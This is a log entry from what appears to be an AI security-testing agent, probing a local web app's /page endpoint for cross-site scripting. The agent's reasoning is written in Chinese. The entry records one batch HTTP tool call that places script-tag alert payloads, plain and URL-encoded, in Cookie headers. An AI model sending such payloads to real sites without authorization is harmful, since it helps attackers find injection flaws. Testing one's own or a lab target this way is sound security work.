# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试 /page 端点 name 参数通过 Cookie 和 POST 方式注入 XSS

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查 name 参数在 Cookie/POST 中的 XSS 回显行为","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32846","concurrent":5,"headers":"Cookie: name=alert(XSS)\nCookie: name=\u003cscript\u003ealert(XSS)\u003c/script\u003e\nCookie: name=%3Cscript%3Ealert(XSS)%3C/script%3E\nContent-Type: application/x-www-form-urlencoded\nContent-Type: application/x-www-form-urlencoded","keyword":"XSS","max-body-size":8192,"method":"GET","paths":"/page\n/page\n/page\n/page\n/page","redirect-times":3,"timeout":10},"human_readable_thought":"测试 /page 端点 name 参数通过 Cookie 和 POST 方式注入 XSS","identifier":"fuzz_page_name_cookie_post_xss","next_movements":[{"id":"fuzz_page_name_cookie_xss","op":"doing"}]}
```

